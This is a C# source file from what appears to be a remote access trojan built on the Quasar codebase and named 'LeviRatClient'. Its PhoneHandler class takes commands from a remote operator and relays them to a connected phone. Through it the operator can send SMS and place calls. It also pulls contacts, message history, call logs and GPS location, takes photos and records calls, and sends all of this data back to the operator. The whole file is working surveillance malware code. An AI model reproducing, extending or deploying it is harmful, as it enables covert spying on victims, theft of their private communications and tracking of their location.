using Quasar.Client.Networking;
using Quasar.Common.Messages;
using Quasar.Common.Models;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using System.Threading.Tasks;
using System.Text;
using System.Text.RegularExpressions;

namespace Quasar.Client.Messages
{
    /// <summary>
    /// Handles messages for phone control functionality.
    /// </summary>
    public class PhoneHandler : IMessageProcessor, IDisposable
    {
        private readonly LeviRatClient _client;
        private PhoneConnection _phoneConnection;
        private string _currentPhoneIp;
        private int _currentPhonePort;

        public PhoneHandler(LeviRatClient client)
        {
            _client = client;
        }

        public bool CanExecute(IMessage message) => message is DoPhoneConnect ||
                                                     message is DoPhoneSendSms ||
                                                     message is DoPhoneMakeCall ||
                                                     message is GetPhoneContacts ||
                                                     message is GetPhoneSms ||
                                                     message is GetPhoneCalls ||
                                                     message is GetPhoneLocation ||
                                                     message is DoPhoneTakePicture ||
                                                     message is DoPhoneRecordCall;

        public bool CanExecuteFrom(ISender sender) => true;

        public void Execute(ISender sender, IMessage message)
        {
            switch (message)
            {
                case DoPhoneConnect msg:
                    ExecuteConnect(sender, msg);
                    break;
                case DoPhoneSendSms msg:
                    ExecuteSendSms(sender, msg);
                    break;
                case DoPhoneMakeCall msg:
                    ExecuteMakeCall(sender, msg);
                    break;
                case GetPhoneContacts msg:
                    ExecuteGetContacts(sender);
                    break;
                case GetPhoneSms msg:
                    ExecuteGetSms(sender);
                    break;
                case GetPhoneCalls msg:
                    ExecuteGetCalls(sender);
                    break;
                case GetPhoneLocation msg:
                    ExecuteGetLocation(sender);
                    break;
                case DoPhoneTakePicture msg:
                    ExecuteTakePicture(sender);
                    break;
                case DoPhoneRecordCall msg:
                    ExecuteRecordCall(sender, msg);
                    break;
            }
        }

        private async void ExecuteConnect(ISender sender, DoPhoneConnect msg)
        {
            try
            {
                if (_phoneConnection != null)
                {
                    _phoneConnection.Dispose();
                }

                _phoneConnection = new PhoneConnection();
                _currentPhoneIp = msg.PhoneIpAddress;
                _currentPhonePort = msg.PhonePort > 0 ? msg.PhonePort : 5555;

                bool connected = await _phoneConnection.ConnectAsync(_currentPhoneIp, _currentPhonePort);
                
                sender.Send(new DoPhoneConnectResponse
                {
                    Success = connected,
                    Message = connected ? "Connexion réussie au téléphone" : "Échec de la connexion au téléphone"
                });
            }
            catch (Exception ex)
            {
                sender.Send(new DoPhoneConnectResponse
                {
                    Success = false,
                    Message = $"Erreur: {ex.Message}"
                });
            }
        }

        private async void ExecuteSendSms(ISender sender, DoPhoneSendSms msg)
        {
            if (!EnsurePhoneConnected())
            {
                return;
            }

            try
            {
                // Envoi SMS via ADB ou serveur HTTP sur le téléphone
                string command = $"SMS_SEND:{msg.PhoneNumber}:{msg.Message}";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                if (response != null && response.Contains("OK"))
                {
                    Debug.WriteLine($"SMS envoyé avec succès à {msg.PhoneNumber}");
                }
                else
                {
                    Debug.WriteLine($"Échec envoi SMS: {response}");
                }
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur envoi SMS: {ex.Message}");
            }
        }

        private async void ExecuteMakeCall(ISender sender, DoPhoneMakeCall msg)
        {
            if (!EnsurePhoneConnected())
            {
                return;
            }

            try
            {
                string command = $"CALL:{msg.PhoneNumber}";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                if (response != null && response.Contains("OK"))
                {
                    Debug.WriteLine($"Appel initié vers {msg.PhoneNumber}");
                }
                else
                {
                    Debug.WriteLine($"Échec appel: {response}");
                }
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur appel: {ex.Message}");
            }
        }

        private async void ExecuteGetContacts(ISender sender)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new GetPhoneContactsResponse { Contacts = new List<PhoneContact>() });
                return;
            }

            try
            {
                string command = "GET_CONTACTS";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                var contacts = new List<PhoneContact>();
                
                if (response != null)
                {
                    // Parser la réponse JSON ou format personnalisé
                    string[] lines = response.Split('\n');
                    foreach (string line in lines)
                    {
                        if (string.IsNullOrWhiteSpace(line)) continue;
                        
                        // Format: ID|NAME|PHONE|EMAIL
                        string[] parts = line.Split('|');
                        if (parts.Length >= 3)
                        {
                            contacts.Add(new PhoneContact
                            {
                                Id = parts.Length > 0 ? parts[0] : Guid.NewGuid().ToString(),
                                Name = parts.Length > 1 ? parts[1] : "",
                                PhoneNumber = parts.Length > 2 ? parts[2] : "",
                                Email = parts.Length > 3 ? parts[3] : ""
                            });
                        }
                    }
                }

                sender.Send(new GetPhoneContactsResponse { Contacts = contacts });
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur recuperation contacts: {ex.Message}");
                sender.Send(new GetPhoneContactsResponse { Contacts = new List<PhoneContact>() });
            }
        }

        private async void ExecuteGetSms(ISender sender)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new GetPhoneSmsResponse { Messages = new List<PhoneSms>() });
                return;
            }

            try
            {
                string command = "GET_SMS";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                var messages = new List<PhoneSms>();
                
                if (response != null)
                {
                    string[] lines = response.Split('\n');
                    foreach (string line in lines)
                    {
                        if (string.IsNullOrWhiteSpace(line)) continue;
                        
                        // Format: ID|ADDRESS|BODY|DATE|TYPE
                        string[] parts = line.Split('|');
                        if (parts.Length >= 4)
                        {
                            DateTime date = DateTime.Now;
                            if (parts.Length > 3 && long.TryParse(parts[3], out long timestamp))
                            {
                                date = DateTimeOffset.FromUnixTimeMilliseconds(timestamp).DateTime;
                            }

                            messages.Add(new PhoneSms
                            {
                                Id = parts.Length > 0 ? parts[0] : Guid.NewGuid().ToString(),
                                Address = parts.Length > 1 ? parts[1] : "",
                                Body = parts.Length > 2 ? parts[2] : "",
                                Date = date,
                                Type = parts.Length > 4 && int.TryParse(parts[4], out int type) ? type : 1
                            });
                        }
                    }
                }

                sender.Send(new GetPhoneSmsResponse { Messages = messages });
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur recuperation SMS: {ex.Message}");
                sender.Send(new GetPhoneSmsResponse { Messages = new List<PhoneSms>() });
            }
        }

        private async void ExecuteGetCalls(ISender sender)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new GetPhoneCallsResponse { Calls = new List<PhoneCall>() });
                return;
            }

            try
            {
                string command = "GET_CALLS";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                var calls = new List<PhoneCall>();
                
                if (response != null)
                {
                    string[] lines = response.Split('\n');
                    foreach (string line in lines)
                    {
                        if (string.IsNullOrWhiteSpace(line)) continue;
                        
                        // Format: ID|NUMBER|NAME|DATE|DURATION|TYPE
                        string[] parts = line.Split('|');
                        if (parts.Length >= 4)
                        {
                            DateTime date = DateTime.Now;
                            if (parts.Length > 3 && long.TryParse(parts[3], out long timestamp))
                            {
                                date = DateTimeOffset.FromUnixTimeMilliseconds(timestamp).DateTime;
                            }

                            calls.Add(new PhoneCall
                            {
                                Id = parts.Length > 0 ? parts[0] : Guid.NewGuid().ToString(),
                                Number = parts.Length > 1 ? parts[1] : "",
                                Name = parts.Length > 2 ? parts[2] : "",
                                Date = date,
                                Duration = parts.Length > 4 && int.TryParse(parts[4], out int duration) ? duration : 0,
                                Type = parts.Length > 5 && int.TryParse(parts[5], out int type) ? type : 1
                            });
                        }
                    }
                }

                sender.Send(new GetPhoneCallsResponse { Calls = calls });
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur recuperation appels: {ex.Message}");
                sender.Send(new GetPhoneCallsResponse { Calls = new List<PhoneCall>() });
            }
        }

        private async void ExecuteGetLocation(ISender sender)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new GetPhoneLocationResponse { Location = null });
                return;
            }

            try
            {
                string command = "GET_LOCATION";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                PhoneLocation location = null;
                
                if (response != null)
                {
                    // Format: LATITUDE|LONGITUDE|ACCURACY|ADDRESS
                    string[] parts = response.Split('|');
                    if (parts.Length >= 2)
                    {
                        if (double.TryParse(parts[0], out double lat) && 
                            double.TryParse(parts[1], out double lon))
                        {
                            location = new PhoneLocation
                            {
                                Latitude = lat,
                                Longitude = lon,
                                Accuracy = parts.Length > 2 && double.TryParse(parts[2], out double acc) ? acc : 0.0,
                                Address = parts.Length > 3 ? parts[3] : ""
                            };
                        }
                    }
                }

                sender.Send(new GetPhoneLocationResponse { Location = location });
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur recuperation localisation: {ex.Message}");
                sender.Send(new GetPhoneLocationResponse { Location = null });
            }
        }

        private async void ExecuteTakePicture(ISender sender)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new DoPhoneTakePictureResponse { ImageData = null });
                return;
            }

            try
            {
                string command = "TAKE_PICTURE";
                byte[] imageData = await _phoneConnection.SendCommandBinaryAsync(command);
                
                sender.Send(new DoPhoneTakePictureResponse { ImageData = imageData });
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur prise photo: {ex.Message}");
                sender.Send(new DoPhoneTakePictureResponse { ImageData = null });
            }
        }

        private async void ExecuteRecordCall(ISender sender, DoPhoneRecordCall msg)
        {
            if (!EnsurePhoneConnected())
            {
                sender.Send(new DoPhoneRecordCallResponse { AudioData = null });
                return;
            }

            try
            {
                string command = msg.StartRecording ? "START_RECORD_CALL" : "STOP_RECORD_CALL";
                string response = await _phoneConnection.SendCommandAsync(command);
                
                if (msg.StartRecording && response != null && response.Contains("OK"))
                {
                    // Attendre un peu puis récupérer l'audio
                    await Task.Delay(1000);
                    byte[] audioData = await _phoneConnection.SendCommandBinaryAsync("GET_RECORDED_CALL");
                    sender.Send(new DoPhoneRecordCallResponse { AudioData = audioData });
                }
                else
                {
                    sender.Send(new DoPhoneRecordCallResponse { AudioData = null });
                }
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Erreur enregistrement appel: {ex.Message}");
                sender.Send(new DoPhoneRecordCallResponse { AudioData = null });
            }
        }

        private bool EnsurePhoneConnected()
        {
            if (_phoneConnection == null || !_phoneConnection.IsConnected)
            {
                Debug.WriteLine("Téléphone non connecté. Veuillez d'abord vous connecter au téléphone.");
                return false;
            }
            return true;
        }

        public void Dispose()
        {
            _phoneConnection?.Dispose();
        }
    }
}

